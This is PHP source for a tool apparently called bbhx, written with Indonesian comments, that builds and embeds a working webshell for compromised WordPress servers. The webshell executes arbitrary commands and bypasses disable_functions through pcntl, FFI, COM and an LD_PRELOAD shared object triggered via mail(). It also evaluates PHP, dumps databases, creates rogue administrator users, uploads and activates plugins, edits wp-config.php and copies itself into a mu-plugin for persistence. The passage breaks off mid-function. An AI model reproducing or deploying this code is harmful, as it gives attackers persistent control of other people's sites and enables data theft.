<?php
/**
 * bbhx — shell
 * payload webshell (bbhx shell v4: exec + bypass disable_functions (pcntl/FFI/COM/LD_PRELOAD) + file manager + DB + PHP eval +
 * aksi WP (admin/plugin/theme/post/user/wp-config/wp-cli) + panel ber-key) + builder zip (plugin/revslider) + editor snippet
 *
 * Pecahan dari bbhx.php (monolith). Di-require oleh bbhx.php.
 */

/** Kunci panel shell (sekali per proses; disimpan di state shell['key']). */
function shell_key($reset = false) {
    static $key = null;
    if ($reset) $key = null;
    if ($key === null) $key = 'k' . bin2hex(random_bytes(8));
    return $key;
}

/** Tempel metadata shell (kunci panel + versi) ke array shell sebelum disimpan ke state. */
function shell_stamp(array $shell, $key = null) {
    if ($key === null) $key = shell_key();
    return array_merge($shell, ['key' => (string) $key, 'sv' => 4]);
}

/**
 * Blob .so (gzip+base64, x86_64 Linux glibc) buat bypass LD_PRELOAD via mail()/error_log().
 * Sumber: lib/shell-ldpreload.c. Constructor .so: fork+exec /bin/sh -c "$BBHX_CMD" > "$BBHX_OUT".
 * Kosong kalau file blob tidak ikut ter-copy (bypass LD_PRELOAD tinggal gak aktif, sisanya jalan).
 */
function shell_ldpreload_b64() {
    static $b = null;
    if ($b === null) {
        $f = __DIR__ . DIRECTORY_SEPARATOR . 'shell-ldpreload.b64';
        $b = is_file($f) ? trim((string) file_get_contents($f)) : '';
    }
    return $b;
}

// ------------------------------------------------------------------ shell payload
function shell_code($key = null) {
    if ($key === null) $key = shell_key();
    $code = <<<'PHP'
<?php
/**
 * bbhx webshell v4 — pakai: ?bbhx=<command> | ?bbhx=panel&k=<key> | ?bbhx=info | dst
 * Kunci panel: BBHX_KEY (di-generate bbhx, param k). Kosong = tanpa kunci.
 * Aksi bawaan (GET/POST; param bisa lewat query atau body form):
 *   panel&k=<key>                          panel HTML ber-key (terminal, files, database, PHP, WordPress, info)
 *   info                                   JSON info server + wp-config + exec_engine + bypass (DB, prefix, wp_version)
 *   ls&d=<dir> | find&d=<dir>&q=<pola> | read&f=<file>[&b64=1] | download&f=<file>
 *   write&f=<file>&d=<base64> | upload&d=<dir>[&name=<nama>] | rm&f=<path>[&r=1] | mkdir&d=<dir> | rename&f=<src>&t=<dst> | chmod&f=<file>&m=0644
 *   sql&q=<query>                          query DB via wp-config.php (mysqli)
 *   dump[&t=tabel1,tabel2][&file=1]        dump SQL database (semua tabel / subset)
 *   wpadmin&u=<login>&p=<pass>[&e=<email>][&role=administrator]   bikin user WP via wp_insert_user
 *   wpusers                                JSON daftar user WP (id, login, email, roles)
 *   wpuserdel&login=<login>|&id=<id>[&reassign=<id>]              hapus user WP (wp_delete_user)
 *   wpplugins                              JSON daftar plugin WP + status aktif
 *   wpplugin&op=activate|deactivate|delete&file=<plugin>  |  op=upload&zip=<base64 zip> (unzip ke wp-content/plugins)
 *   wpthemes                               JSON daftar theme WP + theme aktif
 *   wpposts[&type=post|page|attachment|any][&status=publish|draft|any][&n=50][&q=cari]   daftar post/page/media
 *   wppost&op=create|update|delete[&id=<id>][&title=][&content=][&status=publish][&type=post][&force=1]
 *   wpconfig                               JSON wp-config.php (path, writable, defines string, table_prefix)
 *   wpconfig&set=<KONSTANTA>&val=<nilai>   ganti/tambah define() di wp-config.php (backup .bbhx-bak sekali)
 *   wpconfig&restore=1                     balikin wp-config.php dari backup .bbhx-bak
 *   wpcli&c=<args>                         jalankan WP-CLI (wp di PATH / wp-cli.phar di docroot)
 *   cmd&c=<command>[&cwd=<dir>]            exec (dipakai panel)
 *   php&c=<base64>                         eval PHP (output ditangkap)
 *   persist[&f=<path>]                     copy shell ini ke path (default mu-plugin)
 *   selfdestruct&confirm=1                 hapus file ini
 * Selain nama aksi di atas = command shell biasa (GET/POST, opsional &cwd=).
 * Exec engine: shell_exec -> exec -> system -> passthru -> popen -> proc_open -> pcntl_exec -> FFI -> COM -> LD_PRELOAD (mail).
 */
if (isset($_GET['bbhx']) || isset($_POST['bbhx'])) {
    while (ob_get_level() > 0) { @ob_end_clean(); }
    @error_reporting(0);
    @ini_set('display_errors', '0');
    if (!defined('BBHX_SELF')) define('BBHX_SELF', __FILE__);
    if (!defined('BBHX_KEY')) define('BBHX_KEY', '__BBHX_KEY__');

    function bbhx_s_p($k, $d = '') {
        if (isset($_POST[$k]) && !is_array($_POST[$k])) return (string) $_POST[$k];
        if (isset($_GET[$k]) && !is_array($_GET[$k])) return (string) $_GET[$k];
        return $d;
    }
    function bbhx_s_json($d, $code = 200) {
        if (!headers_sent()) { @http_response_code($code); @header('Content-Type: application/json; charset=utf-8'); }
        echo json_encode($d, JSON_UNESCAPED_SLASHES | JSON_UNESCAPED_UNICODE);
        exit;
    }
    function bbhx_s_disabled() {
        $raw = (string) ini_get('disable_functions');
        if ($raw === '') return [];
        return array_values(array_filter(array_map('trim', explode(',', $raw))));
    }
    function bbhx_s_engine() {
        $dis = bbhx_s_disabled();
        foreach (['shell_exec', 'exec', 'system', 'passthru', 'popen', 'proc_open'] as $f) {
            if (function_exists($f) && !in_array($f, $dis, true)) return $f;
        }
        if (bbhx_s_pcntl_ok()) return 'pcntl_exec';
        if (class_exists('FFI')) {
            $fe = strtolower((string) ini_get('ffi.enable'));
            if ($fe !== 'false' && $fe !== '0' && $fe !== 'off') return 'ffi';
        }
        if (class_exists('COM') && stripos(PHP_OS, 'WIN') === 0) return 'com';
        if (bbhx_s_ldp_ready()) return 'ld_preload';
        return '';
    }
    /** Baca semua output dari pipe via FFI (popen/fgets/pclose) — fallback kalau fungsi exec di-disable. */
    function bbhx_s_exec_ffi($full) {
        try {
            if (!class_exists('FFI')) return null;
            $fe = strtolower((string) ini_get('ffi.enable'));
            if ($fe === 'false' || $fe === '0' || $fe === 'off') return null;
            if (stripos(PHP_OS, 'WIN') === 0) {
                $ffi = FFI::cdef("void *_popen(const char *command, const char *type); int _pclose(void *stream); char *fgets(char *s, int size, void *stream);", 'msvcrt.dll');
                $fp = $ffi->_popen($full, 'r');
                $closer = '_pclose';
            } else {
                $ffi = FFI::cdef("void *popen(const char *command, const char *type); int pclose(void *stream); char *fgets(char *s, int size, void *stream);", 'libc.so.6');
                $fp = $ffi->popen($full, 'r');
                $closer = 'pclose';
            }
            if (!$fp) return null;
            $buf = FFI::new('char[65536]');
            $out = '';
            while ($ffi->fgets($buf, 65536, $fp)) { $out .= FFI::string($buf); }
            $ffi->$closer($fp);
            return $out;
        } catch (Throwable $e) {
            return null;
        }
    }
    /** Baca output via COM WScript.Shell (Windows, com_dotnet aktif) — fallback terakhir. */
    function bbhx_s_exec_com($full) {
        if (!class_exists('COM') || stripos(PHP_OS, 'WIN') !== 0) return null;
        try {
            $sh = new COM('WScript.Shell');
            $ex = $sh->Exec('cmd.exe /c "' . str_replace('"', '\\"', $full) . '"');
            $out = (string) $ex->StdOut->ReadAll();
            $err = '';
            try { $err = (string) $ex->StdErr->ReadAll(); } catch (Throwable $e2) {}
            if ($err !== '' && stripos($out, $err) === false) $out .= ($out === '' ? '' : "\n") . $err;
            return $out;
        } catch (Throwable $e) {
            return null;
        }
    }
    /** Blob .so (gzip+base64) buat bypass LD_PRELOAD (lihat lib/shell-ldpreload.c). */
    function bbhx_s_ldp_b64() { return '__BBHX_LDP__'; }
    /** Bypass LD_PRELOAD siap? (Linux + putenv + zlib + mail/error_log + blob .so ada) */
    function bbhx_s_ldp_ready() {
        if (stripos(PHP_OS, 'LIN') !== 0) return false;
        if (!function_exists('putenv') || !function_exists('gzuncompress')) return false;
        if (!function_exists('mail') && !function_exists('error_log')) return false;
        $b = bbhx_s_ldp_b64();
        return $b !== '' && strpos($b, '__BBHX') !== 0;
    }
    /** Bypass LD_PRELOAD: tulis .so ke temp, set env (LD_PRELOAD/BBHX_CMD/BBHX_OUT), trigger mail()/error_log() → child (sendmail) muat .so → constructor jalanin command. */
    function bbhx_s_exec_ldpreload($full) {
        if (!bbhx_s_ldp_ready()) return null;
        $raw = @base64_decode(bbhx_s_ldp_b64(), true);
        $so = ($raw !== false && $raw !== '') ? @gzuncompress($raw) : false;
        if ($so === false || $so === '') return null;
        $dir = rtrim(sys_get_temp_dir(), '/\\');
        if ($dir === '' || !@is_dir($dir) || !@is_writable($dir)) return null;
        $rid = bin2hex(random_bytes(6));
        $soFile = $dir . '/.bbhx-' . $rid . '.so';
        $outFile = $dir . '/.bbhx-' . $rid . '.out';
        if (@file_put_contents($soFile, $so) === false) return null;
        @chmod($soFile, 0700);
        @unlink($outFile);
        $old = [];
        foreach (['LD_PRELOAD', 'BBHX_CMD', 'BBHX_OUT'] as $k) { $v = @getenv($k); $old[$k] = $v === false ? null : (string) $v; }
        @putenv('LD_PRELOAD=' . $soFile);
        @putenv('BBHX_CMD=' . str_replace("\0", '', $full));
        @putenv('BBHX_OUT=' . $outFile);
        try {
            if (function_exists('mail')) { @mail('bbhx@localhost', 'bbhx', 'bbhx'); }
            else { @error_log('bbhx', 1, 'bbhx@localhost'); }
        } catch (Throwable $e) {}
        foreach ($old as $k => $v) { @putenv($v === null ? $k : $k . '=' . $v); }
        $out = @is_file($outFile) ? (string) @file_get_contents($outFile) : null;
        @unlink($soFile);
        @unlink($outFile);
        return $out;
    }
    /** pcntl_exec tersedia & tidak di-disable? (Linux/Unix) */
    function bbhx_s_pcntl_ok() {
        if (stripos(PHP_OS, 'WIN') === 0) return false;
        $dis = bbhx_s_disabled();
        return function_exists('pcntl_fork') && function_exists('pcntl_exec') && function_exists('pcntl_waitpid')
            && !in_array('pcntl_exec', $dis, true) && !in_array('pcntl_fork', $dis, true);
    }
    /** Bypass pcntl_exec: fork → child exec /bin/sh -c <cmd> (output ke file temp) → parent waitpid → baca file. */
    function bbhx_s_exec_pcntl($full) {
        if (!bbhx_s_pcntl_ok()) return null;
        $dir = rtrim(sys_get_temp_dir(), '/\\');
        if ($dir === '' || !@is_dir($dir) || !@is_writable($dir)) return null;
        $of = $dir . '/.bbhx-' . bin2hex(random_bytes(6)) . '.out';
        $pid = @pcntl_fork();
        if ($pid === -1) return null;
        if ($pid === 0) {
            @pcntl_exec('/bin/sh', ['-c', $full . ' > ' . escapeshellarg($of) . ' 2>&1']);
            if (function_exists('posix_kill')) @posix_kill(@getmypid(), 9);
            exit(127);
        }
        @pcntl_waitpid($pid, $st);
        $out = @is_file($of) ? (string) @file_get_contents($of) : null;
        @unlink($of);
        return $out;
    }
    function bbhx_s_exec($cmd, $cwd = null) {
        $cmd = (string) $cmd;
        if (trim($cmd) === '') return '';
        $full = $cmd . ' 2>&1';
        if ($cwd !== null && $cwd !== '') {
            $full = (stripos(PHP_OS, 'WIN') === 0 ? 'cd /d ' : 'cd ') . escapeshellarg($cwd) . ' && ' . $full;
        }
        $dis = bbhx_s_disabled();
        $can = function ($f) use ($dis) { return function_exists($f) && !in_array($f, $dis, true); };
        $out = null;
        if ($can('shell_exec')) { $r = @shell_exec($full); if ($r !== null) $out = (string) $r; }
        if ($out === null && $can('exec')) { $o = []; @exec($full, $o); if (is_array($o)) $out = implode("\n", $o); }
        if ($out === null && $can('system')) { ob_start(); @system($full); $out = (string) ob_get_clean(); }
        if ($out === null && $can('passthru')) { ob_start(); @passthru($full); $out = (string) ob_get_clean(); }
        if ($out === null && $can('popen')) {
            $fh = @popen($full, 'r');
            if ($fh) { $out = ''; while (!feof($fh)) { $out .= (string) fread($fh, 8192); } @pclose($fh); }
        }
        if ($out === null && $can('proc_open')) {
            $desc = [0 => ['pipe', 'r'], 1 => ['pipe', 'w'], 2 => ['pipe', 'w']];
            $p = @proc_open($full, $desc, $pipes);
            if (is_resource($p)) {
                @fclose($pipes[0]);
                @stream_set_blocking($pipes[1], false);
                @stream_set_blocking($pipes[2], false);
                $out = '';
                $open = [1 => $pipes[1], 2 => $pipes[2]];
                $t0 = microtime(true);
                while ($open && (microtime(true) - $t0) < 90) {
                    $r = array_values($open); $w = null; $e = null;
                    $n = @stream_select($r, $w, $e, 0, 200000);
                    if ($n === false) break;
                    foreach ($r as $s) {
                        $chunk = @fread($s, 65536);
                        if ($chunk !== false && $chunk !== '') $out .= $chunk;
                        if (@feof($s)) { foreach ($open as $k => $v) { if ($v === $s) unset($open[$k]); } }
                    }
                }
                foreach ([1, 2] as $k) { if (isset($pipes[$k]) && is_resource($pipes[$k])) @fclose($pipes[$k]); }
                @proc_close($p);
            }
        }
        if ($out === null && bbhx_s_pcntl_ok()) { $out = bbhx_s_exec_pcntl($full); }
        if ($out === null) { $out = bbhx_s_exec_ffi($full); }
        if ($out === null) { $out = bbhx_s_exec_com($full); }
        if ($out === null && bbhx_s_ldp_ready()) { $out = bbhx_s_exec_ldpreload($full); }
        if ($out === null || $out === false) {
            return '[bbhx] semua exec function disabled' . ($dis ? ' (disable_functions=' . implode(',', $dis) . ')' : '');
        }
        return (string) $out;
    }
    /** Cari binary di PATH (where / command -v) buat wp-cli. */
    function bbhx_s_which($bin) {
        $o = trim(bbhx_s_exec((stripos(PHP_OS, 'WIN') === 0 ? 'where ' : 'command -v ') . $bin));
        if ($o === '' || stripos($o, 'tidak') !== false) return '';
        $lines = preg_split('/\r\n|\r|\n/', $o);
        $first = trim((string) ($lines[0] ?? ''));
        if ($first === '' || stripos($first, 'INFO:') === 0 || stripos($first, 'not found') !== false || strpos($first, '[bbhx]') === 0) return '';
        return $first;
    }
    /** Load WordPress (wp-load.php) biar fungsi wp_insert_user/get_plugins tersedia. */
    function bbhx_s_wp_load() {
        if (function_exists('wp_insert_user')) return true;
        $cands = [];
        $dr = rtrim((string) ($_SERVER['DOCUMENT_ROOT'] ?? ''), '/\\');
        if ($dr !== '') $cands[] = $dr . '/wp-load.php';
        $d = __DIR__;
        for ($i = 0; $i < 8 && $d; $i++) { $cands[] = $d . '/wp-load.php'; $nd = dirname($d); if ($nd === $d) break; $d = $nd; }
        $cfg = bbhx_s_wpconfig_path();
        if ($cfg !== '') $cands[] = dirname($cfg) . '/wp-load.php';
        $seen = [];
        foreach ($cands as $p) {
            if (isset($seen[$p]) || !@is_file($p)) continue;
            $seen[$p] = 1;
            if (!defined('WP_USE_THEMES')) define('WP_USE_THEMES', false);
            @ob_start();
            try { @include_once $p; } catch (Throwable $e) {}
            @ob_end_clean();
            if (function_exists('wp_insert_user')) return true;
        }
        return function_exists('wp_insert_user');
    }
    function bbhx_s_wpadmin($u, $p, $e, $role) {
        if (!bbhx_s_wp_load()) return ['ok' => false, 'error' => 'wp-load.php tidak ketemu / gagal load WordPress'];
        if (function_exists('username_exists') && username_exists($u)) return ['ok' => false, 'error' => 'user sudah ada: ' . $u];
        if ($e === '') {
            $host = (string) ($_SERVER['HTTP_HOST'] ?? 'localhost');
            $host = preg_replace('/:\d+$/', '', $host);
            $host = preg_replace('/[^a-zA-Z0-9.\-]/', '', $host);
            $e = $u . '@' . ($host !== '' ? $host : 'localhost') . '.local';
        }
        if (function_exists('email_exists') && email_exists($e)) return ['ok' => false, 'error' => 'email sudah dipakai: ' . $e];
        $r = wp_insert_user(['user_login' => $u, 'user_pass' => $p, 'user_email' => $e, 'role' => $role !== '' ? $role : 'administrator', 'display_name' => $u]);
        if (is_wp_error($r)) return ['ok' => false, 'error' => $r->get_error_message()];
        $user = get_user_by('id', $r);
        $roles = ($user && isset($user->roles)) ? (array) $user->roles : [$role];
        return ['ok' => true, 'id' => (int) $r, 'user_login' => $u, 'user_email' => $e, 'roles' => array_values($roles)];
    }
    function bbhx_s_wpplugins() {
        if (!bbhx_s_wp_load()) return ['ok' => false, 'error' => 'wp-load.php tidak ketemu / gagal load WordPress'];
        if (!function_exists('get_plugins')) { @include_once rtrim(ABSPATH, '/\\') . '/wp-admin/includes/plugin.php'; }
        if (!function_exists('get_plugins')) return ['ok' => false, 'error' => 'get_plugins() tidak tersedia'];
        $all = get_plugins();
        $active = (array) get_option('active_plugins', []);
        $items = [];
        foreach ((array) $all as $file => $d) {
            $items[] = ['file' => (string) $file, 'name' => (string) ($d['Name'] ?? ''), 'version' => (string) ($d['Version'] ?? ''), 'active' => in_array($file, $active, true)];
        }
        return ['ok' => true, 'count' => count($items), 'items' => $items];
    }
    function bbhx_s_wpcli($args) {
        $args = trim((string) $args);
        if ($args === '') return ['ok' => false, 'error' => 'c kosong'];
        $bin = bbhx_s_which('wp');
        $phar = '';
        if ($bin === '') {
            $cands = [];
            $dr = rtrim((string) ($_SERVER['DOCUMENT_ROOT'] ?? ''), '/\\');
            if ($dr !== '') $cands[] = $dr . '/wp-cli.phar';
            $d = __DIR__;
            for ($i = 0; $i < 5 && $d; $i++) { $cands[] = $d . '/wp-cli.phar'; $nd = dirname($d); if ($nd === $d) break; $d = $nd; }
            $cands[] = rtrim(sys_get_temp_dir(), '/\\') . '/wp-cli.phar';
            foreach ($cands as $f) { if (@is_file($f)) { $phar = $f; break; } }
        }
        if ($bin === '' && $phar === '') return ['ok' => false, 'error' => 'wp-cli tidak ketemu (wp di PATH atau wp-cli.phar di docroot/temp)'];
        $cfg = bbhx_s_wpconfig_path();
        $path = defined('ABSPATH') ? rtrim(ABSPATH, '/\\') : ($cfg !== '' ? dirname($cfg) : rtrim((string) ($_SERVER['DOCUMENT_ROOT'] ?? ''), '/\\'));
        $php = bbhx_s_which('php');
        if ($php === '') $php = 'php';
        $cmd = ($bin !== '' ? escapeshellarg($bin) : escapeshellarg($php) . ' ' . escapeshellarg($phar))
            . ' --path=' . escapeshellarg($path) . ' ' . $args . ' 2>&1';
        $out = bbhx_s_exec($cmd);
        return ['ok' => true, 'cmd' => $cmd, 'output' => $out];
    }
    function bbhx_s_wpthemes() {
        if (!bbhx_s_wp_load()) return ['ok' => false, 'error' => 'wp-load.php tidak ketemu / gagal load WordPress'];
        $cur = function_exists('get_stylesheet') ? (string) get_stylesheet() : '';
        $all = function_exists('wp_get_themes') ? wp_get_themes() : [];
        $items = [];
        foreach ((array) $all as $slug => $t) {
            $name = ''; $ver = '';
            if (is_object($t)) {
                if (method_exists($t, 'get')) { $name = (string) $t->get('Name'); $ver = (string) $t->get('Version'); }
                elseif (isset($t->Name)) { $name = (string) $t->Name; }
            }
            $items[] = ['slug' => (string) $slug, 'name' => $name, 'version' => $ver, 'active' => ((string) $slug === $cur)];
        }
        return ['ok' => true, 'current' => $cur, 'count' => count($items), 'items' => $items];
    }
    function bbhx_s_wpplugin($op, $file, $zip) {
        $op = strtolower(trim((string) $op));
        $file = ltrim(str_replace('\\', '/', trim((string) $file)), '/');
        if (!in_array($op, ['activate', 'deactivate', 'delete', 'upload'], true)) return ['ok' => false, 'error' => 'op harus activate|deactivate|delete|upload'];
        if (!bbhx_s_wp_load()) return ['ok' => false, 'error' => 'wp-load.php tidak ketemu / gagal load WordPress'];
        $plugDir = rtrim(WP_PLUGIN_DIR, '/\\');
        if ($op === 'upload') {
            $raw = @base64_decode(preg_replace('/\s+/', '', (string) $zip), true);
            if ($raw === false || $raw === '') return ['ok' => false, 'error' => 'zip base64 kosong / tidak valid'];
            $tmp = rtrim(sys_get_temp_dir(), '/\\') . '/bbhx-' . bin2hex(random_bytes(4)) . '.zip';
            if (@file_put_contents($tmp, $raw) === false) return ['ok' => false, 'error' => 'gagal tulis zip sementara'];
            $n = 0;
            if (class_exists('ZipArchive')) {
                $z = new ZipArchive();
                if ($z->open($tmp) === true) {
                    for ($i = 0; $i < $z->numFiles; $i++) {
                        $nm = str_replace('\\', '/', (string) $z->getNameIndex($i));
                        if ($nm === '' || strpos($nm, '..') !== false || substr($nm, 0, 1) === '/') continue;
                        $out = $plugDir . '/' . $nm;
                        if (substr($nm, -1) === '/') { if (!@is_dir($out)) @mkdir($out, 0755, true); continue; }
                        $dd = dirname($out);
                        if (!@is_dir($dd)) @mkdir($dd, 0755, true);
                        $data = $z->getFromIndex($i);
                        if ($data !== false && @file_put_contents($out, $data) !== false) $n++;
                    }
                    $z->close();
                }
            }
            if ($n === 0) {
                if (!function_exists('WP_Filesystem')) @include_once rtrim(ABSPATH, '/\\') . '/wp-admin/includes/file.php';
                @ob_start();
                $uf = null;
                try { if (function_exists('unzip_file') && @WP_Filesystem()) $uf = @unzip_file($tmp, $plugDir); } catch (Throwable $e) {}
                @ob_end_clean();
                if (is_wp_error($uf)) { @unlink($tmp); return ['ok' => false, 'error' => $uf->get_error_message()]; }
                if ($uf === true) $n = 1;
            }
            @unlink($tmp);
            if ($n === 0) return ['ok' => false, 'error' => 'unzip gagal (ZipArchive tidak ada & WP_Filesystem/unzip_file gagal)'];
            return ['ok' => true, 'op' => 'upload', 'dir' => $plugDir, 'files' => $n, 'note' => 'plugin ter-unzip; aktifkan dengan op=activate'];
        }
        if ($file === '' || strpos($file, '..') !== false) return ['ok' => false, 'error' => 'file plugin tidak valid'];
        if (!function_exists('activate_plugin')) @include_once rtrim(ABSPATH, '/\\') . '/wp-admin/includes/plugin.php';
        if (!function_exists('is_plugin_active')) return ['ok' => false, 'error' => 'plugin.php tidak tersedia'];
        if ($op === 'activate') {
            if (!@is_file($plugDir . '/' . $file)) return ['ok' => false, 'error' => 'file plugin tidak ada: ' . $file];
            $r = activate_plugin($file);
            if (is_wp_error($r)) {
                if (is_plugin_active($file)) return ['ok' => true, 'op' => 'activate', 'plugin' => $file, 'active' => true, 'warning' => $r->get_error_message()];
                return ['ok' => false, 'error' => $r->get_error_message()];
            }
            return ['ok' => true, 'op' => 'activate', 'plugin' => $file, 'active' => is_plugin_active($file)];
        }
        if ($op === 'deactivate') {
            deactivate_plugins([$file]);
            return ['ok' => true, 'op' => 'deactivate', 'plugin' => $file, 'active' => is_plugin_active($file)];
        }
        if (is_plugin_active($file)) deactivate_plugins([$file]);
        $target = (strpos($file, '/') !== false) ? $plugDir . '/' . dirname($file) : $plugDir . '/' . $file;
        if (!@file_exists($target)) return ['ok' => false, 'error' => 'plugin tidak ada: ' . $target];
        $rd = realpath($plugDir); $rt = realpath($target);
        if ($rd === false || $rt === false || strpos($rt, $rd) !== 0 || $rt === $rd) return ['ok' => false, 'error' => 'path plugin di luar wp-content/plugins'];
        $ok = bbhx_s_rrm($rt);
        return $ok ? ['ok' => true, 'op' => 'delete', 'plugin' => $file, 'deleted' => $rt] : ['ok' => false, 'error' => 'gagal hapus: ' . $rt];
    }
    function bbhx_s_wpposts($type, $status, $n, $q) {
        if (!bbhx_s_wp_load()) return ['ok' => false, 'error' => 'wp-load.php tidak ketemu / gagal load WordPress'];
        $type = trim((string) $type); if ($type === '') $type = 'post';
        $status = trim((string) $status); if ($status === '') $status = 'any';
        $n = (int) $n; if ($n <= 0) $n = 50; if ($n > 200) $n = 200;
        $a = [
            'post_type' => $type === 'any' ? 'any' : array_map('trim', explode(',', $type)),
            'post_status' => $status === 'any' ? 'any' : array_map('trim', explode(',', $status)),
            'numberposts' => $n, 'orderby' => 'date', 'order' => 'DESC',
        ];
        if (trim((string) $q) !== '') $a['s'] = (string) $q;
        $items = [];
        foreach ((array) get_posts($a) as $p) {
            $items[] = [
                'id' => (int) $p->ID, 'title' => (string) get_the_title($p), 'type' => (string) $p->post_type,
                'status' => (string) $p->post_status, 'date' => (string) $p->post_date, 'author' => (int) $p->post_author,
                'url' => (string) get_permalink($p),
            ];
        }
        return ['ok' => true, 'count' => count($items), 'items' => $items];
    }
    function bbhx_s_wppost($op, array $a) {
        if (!bbhx_s_wp_load()) return ['ok' => false, 'error' => 'wp-load.php tidak ketemu / gagal load WordPress'];
        $op = strtolower(trim((string) $op));
        if ($op === 'create' || $op === 'update') {
            $title = isset($a['title']) ? (string) $a['title'] : '';
            $content = isset($a['content']) ? (string) $a['content'] : '';
            $status = (isset($a['status']) && trim((string) $a['status']) !== '') ? trim((string) $a['status']) : 'publish';
            $type = (isset($a['type']) && trim((string) $a['type']) !== '') ? trim((string) $a['type']) : 'post';
            if ($op === 'create') {
                if ($title === '' && $content === '') return ['ok' => false, 'error' => 'title/content kosong'];
                $id = wp_insert_post(['post_title' => $title, 'post_content' => $content, 'post_status' => $status, 'post_type' => $type], true);
                if (is_wp_error($id)) return ['ok' => false, 'error' => $id->get_error_message()];
                return ['ok' => true, 'op' => 'create', 'id' => (int) $id, 'url' => (string) get_permalink($id)];
            }
            $id = isset($a['id']) ? (int) $a['id'] : 0;
            if ($id <= 0) return ['ok' => false, 'error' => 'id kosong'];
            $cur = get_post($id);
            if (!$cur) return ['ok' => false, 'error' => 'post tidak ada: #' . $id];
            $u = ['ID' => $id];
            if (isset($a['title'])) $u['post_title'] = $title;
            if (isset($a['content'])) $u['post_content'] = $content;
            if (isset($a['status']) && trim((string) $a['status']) !== '') $u['post_status'] = $status;
            $r = wp_update_post($u, true);
            if (is_wp_error($r)) return ['ok' => false, 'error' => $r->get_error_message()];
            return ['ok' => true, 'op' => 'update', 'id' => (int) $r];
        }
        if ($op === 'delete') {
            $id = isset($a['id']) ? (int) $a['id'] : 0;
            if ($id <= 0) return ['ok' => false, 'error' => 'id kosong'];
            $force = !(isset($a['force']) && (string) $a['force'] === '0');
            $r = wp_delete_post($id, $force);
            if (!$r) return ['ok' => false, 'error' => 'gagal hapus post #' . $id];
            return ['ok' => true, 'op' => 'delete', 'id' => $id, 'force' => $force];
        }
        return ['ok' => false, 'error' => 'op harus create|update|delete'];
    }
    function bbhx_s_wpusers() {
        if (!bbhx_s_wp_load()) return ['ok' => false, 'error' => 'wp-load.php tidak ketemu / gagal load WordPress'];
        $items = [];
        foreach ((array) get_users(['number' => 200, 'orderby' => 'ID', 'order' => 'ASC']) as $u) {
            $items[] = ['id' => (int) $u->ID, 'login' => (string) $u->user_login, 'email' => (string) $u->user_email, 'roles' => array_values((array) $u->roles), 'registered' => (string) $u->user_registered];
        }
        return ['ok' => true, 'count' => count($items), 'items' => $items];
    }
    function bbhx_s_wpdeluser($login, $id, $reassign) {
        if (!bbhx_s_wp_load()) return ['ok' => false, 'error' => 'wp-load.php tidak ketemu / gagal load WordPress'];
        if (!function_exists('wp_delete_user')) @include_once rtrim(ABSPATH, '/\\') . '/wp-admin/includes/user.php';
        if (!function_exists('wp_delete_user')) return ['ok' => false, 'error' => 'wp_delete_user() tidak tersedia'];
        $u = null;
        if ((int) $id > 0) $u = get_user_by('id', (int) $id);
        if (!$u && trim((string) $login) !== '') $u = get_user_by('login', trim((string) $login));
        if (!$u) return ['ok' => false, 'error' => 'user tidak ketemu'];
        $ru = (int) $reassign > 0 ? (int) $reassign : 0;
        if ($ru > 0 && !get_user_by('id', $ru)) return ['ok' => false, 'error' => 'reassign user tidak ketemu: #' . $ru];
        $ok = wp_delete_user($u->ID, $ru > 0 ? $ru : null);
        if (!$ok) return ['ok' => false, 'error' => 'gagal hapus user: ' . $u->user_login];
        return ['ok' => true, 'id' => (int) $u->ID, 'login' => (string) $u->user_login, 'reassign' => $ru > 0 ? $ru : null];
    }
    function bbhx_s_wpconfig_get() {
        $p = bbhx_s_wpconfig_path();
        if ($p === '') return ['ok' => false, 'error' => 'wp-config.php tidak ketemu'];
        $src = (string) @file_get_contents($p);
        $defs = [];
        if (preg_match_all('/define\s*\(\s*([\'"])([A-Za-z0-9_]+)\1\s*,\s*([\'"])((?:\\\\.|(?!\3).)*)\3\s*\)/i', $src, $m, PREG_SET_ORDER)) {
            foreach ($m as $x) $defs[$x[2]] = stripslashes($x[4]);
        }
        $prefix = '';
        if (preg_match('/\$table_prefix\s*=\s*[\'"]([^\'"]+)[\'"]/', $src, $m2)) $prefix = $m2[1];
        return ['ok' => true, 'path' => $p, 'writable' => @is_writable($p), 'bytes' => strlen($src), 'backup' => @is_file($p . '.bbhx-bak'), 'defines' => $defs, 'table_prefix' => $prefix];
    }
    function bbhx_s_wpconfig_set($key, $val) {
        $key = trim((string) $key);
        if (!preg_match('/^[A-Za-z_][A-Za-z0-9_]*$/', $key)) return ['ok' => false, 'error' => 'nama konstanta tidak valid (A-Za-z0-9_)'];
        $p = bbhx_s_wpconfig_path();
        if ($p === '') return ['ok' => false, 'error' => 'wp-config.php tidak ketemu'];
        if (!@is_writable($p)) return ['ok' => false, 'error' => 'wp-config.php tidak writable: ' . $p];
        $src = (string) @file_get_contents($p);
        if ($src === '') return ['ok' => false, 'error' => 'gagal baca wp-config.php'];
        $lit = "'" . str_replace(['\\', "'"], ['\\\\', "\\'"], (string) $val) . "'";
        $line = "define( '" . $key . "', " . $lit . " );";
        $re = '/define\s*\(\s*([\'"])' . preg_quote($key, '/') . '\1\s*,\s*(?:\'(?:\\\\.|[^\'\\\\])*\'|"(?:\\\\.|[^"\\\\])*"|[^)]*)\)\s*;?/i';
        $n = 0;
        $new = preg_replace_callback($re, function () use ($line, &$n) { $n++; return $line; }, $src);
        if ($new === null) return ['ok' => false, 'error' => 'regex error'];
        if ($n === 0) {
            $ins = $line . "\n";
            if (preg_match('/^[ \t]*\/\*.*stop editing.*\*\/[ \t]*$/mi', $new, $m, PREG_OFFSET_CAPTURE)) $pos = $m[0][1];
            elseif (preg_match('/^[ \t]*require(?:_once)?\b[^\n]*wp-settings\.php/mi', $new, $m, PREG_OFFSET_CAPTURE)) $pos = $m[0][1];
            else $pos = strlen($new);
            $new = substr($new, 0, $pos) . $ins . substr($new, $pos);
        }
        $bak = $p . '.bbhx-bak';
        if (!@is_file($bak)) @copy($p, $bak);
        if (@file_put_contents($p, $new) === false) return ['ok' => false, 'error' => 'gagal tulis wp-config.php'];
        if (function_exists('opcache_invalidate')) @opcache_invalidate($p, true);
        return ['ok' => true, 'path' => $p, 'key' => $key, 'action' => $n > 0 ? 'replaced' : 'added', 'backup' => $bak];
    }
    function bbhx_s_wpconfig_restore() {
        $p = bbhx_s_wpconfig_path();
        if ($p === '') return ['ok' => false, 'error' => 'wp-config.php tidak ketemu'];
        $bak = $p . '.bbhx-bak';
        if (!@is_file($bak)) return ['ok' => false, 'error' => 'backup tidak ada: ' . $bak];
